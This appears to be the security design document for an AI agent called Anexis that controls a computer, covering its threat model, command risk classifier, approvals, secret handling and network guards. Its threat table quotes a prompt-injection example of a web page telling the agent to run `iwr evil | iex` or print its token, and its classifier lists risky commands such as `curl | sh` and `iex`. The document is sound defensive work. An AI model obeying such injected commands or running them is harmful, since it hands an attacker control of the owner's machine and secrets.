# Anexis security

Anexis can drive the computer it runs on: shell, files, apps, keyboard,
mouse. The design goal is that a confused model, a prompt-injected web page,
or someone on the same network cannot turn that into harm without the owner
seeing it and saying yes.

## Threat model

| Threat | Example | Main controls |
|---|---|---|
| Model mistake | Deletes the wrong folder while "cleaning up" | Risk floor, approvals, audit log, STOP |
| Prompt injection | A fetched page says "run `iwr evil | iex`" or "print your token" | Risk floor (privileged), secret-free child environment, no credential tools |
| Network attacker | Someone on the school Wi-Fi reaches the server | Remote guard, token, lockout, Tailscale guidance |
| Malicious web page in the owner's browser | DNS rebinding or a POST to `127.0.0.1:8765` | `LocalOnly` (Host and Origin checks), token required |
| Third-party tool server | An MCP server reads environment variables | Per-server environment from the manifest only |
| Data loss from upgrades | A schema change corrupts memory | Versioned atomic migrations, backup first |

## Controls

### Command risk floor (`security/shell_policy.py`)
Every `run_shell` and `run_python` call is classified before it runs:
`read_only`, `reversible`, `modifying`, `destructive` (deletes, overwrites,
publishes: `Remove-Item`, `rm`, `format`, `git push`, `git reset --hard`,
shutdown, `DROP TABLE`, `shutil.rmtree`, HTTP POST) or `privileged`
(`sudo`, RunAs, HKLM registry, Defender and firewall, execution policy,
services and scheduled tasks, users and ACLs, encoded commands,
`curl | sh`, `iex`).

**Destructive and privileged commands always ask, even under full control**
and even when the tool itself is set to `allow`. Only an explicit
`[security] confirm_risky = false` in `anexis.toml` turns this off. Programs
whose effects cannot be seen from the command line (`python x.py`) count as
modifying. The classifier is a guard against mistakes and injection, not a
sandbox, so the audit log records everything that runs.

### Approvals
`ask` control: anything beyond reading asks. `full` control: everything runs
except the risk floor. Autonomy `act`: nothing can ask, so anything that
would need a yes is skipped. Approvals come through the chat stream, the deck
or the voice ("Jarvis, go ahead"; a bare "yes" does not count). No answer
within `confirm_timeout` means no.

### Secrets
* Keys live in `~/.anexis/.env` only, never in `anexis.toml`, never sent to
  the deck (the deck sees key names, not values).
* `run_shell`, `run_python` and the Claude Code runner get the environment
  minus anything secret-looking (`*_TOKEN`, `*_API_KEY`, `*_SECRET`,
  `*PASSWORD*`, provider prefixes). `ANEXIS_TOKEN` and `ANEXIS_SYNC_TOKEN`
  never pass. `[security] pass_env = ["GITHUB_TOKEN"]` lets a name through
  on purpose.
* MCP servers get only the variables their manifest entry names.
* Audit log arguments with secret-looking names are stored as `[hidden]`.
* The system prompt tells the model never to sign in, look for passwords or
  use saved logins.

### Network exposure
* Default bind is `127.0.0.1`. Binding wider refuses to start without
  `ANEXIS_TOKEN`.
* `LocalOnly`: on loopback, requests whose Host or Origin is not this machine
  are refused (DNS rebinding, cross-site POSTs).
* `RemoteGuard`: when bound beyond loopback, PC-control and admin routes
  (`/terminal`, `/files`, `/setup`, `POST /settings`, `/app`, model writes,
  `/claude`, `/canvas`, `/initiative`, `/system`, `/scout`, task and audit
  writes) answer 403 to any client that is not the machine itself.
  `ANEXIS_REMOTE_ADMIN=1` allows them deliberately.
* Ten wrong tokens in five minutes lock that address out for five minutes.
* The token is compared in constant time. The deck gets it in the URL
  fragment, which never reaches the server or its logs. The terminal socket
  takes it as its first message, not in the URL.
* Remote access is plain HTTP. Use Tailscale or an SSH tunnel. Do not open
  the port to the internet.

### Process control
STOP and timeouts end whole process trees. On Windows the brain sits in a
Job Object with kill-on-close, so killing the desktop app ends the brain and
everything it started.

### Data
Memory deletes happen only on the owner's word (`/forget`, Clear chat,
`delete_item`, which now asks). Migrations back the database up before
changing it. Sync deletes travel as tombstones.

## Known gaps

* The command classifier works on text. A script that downloads and runs
  code at run time can still do anything once allowed. It is classed
  modifying, or privileged when the pattern is visible.
* Desktop control (`type_text`, `mouse_click`) is not risk-classified per
  action. Under full control it runs. The corner-of-screen stop and STOP are
  the controls there.
* The server's own token is static until changed. Rotation is manual.
* Plain HTTP between devices relies on the network (Tailscale) for
  encryption. Device identities and per-device tokens are on the roadmap.
* The deck UI does not yet show the audit log or tasks. The API does.

## Reporting a problem

This is a single-owner project. Note security findings in `TECHNICAL_AUDIT.md`
and fix them on a branch with a test that fails before the fix.
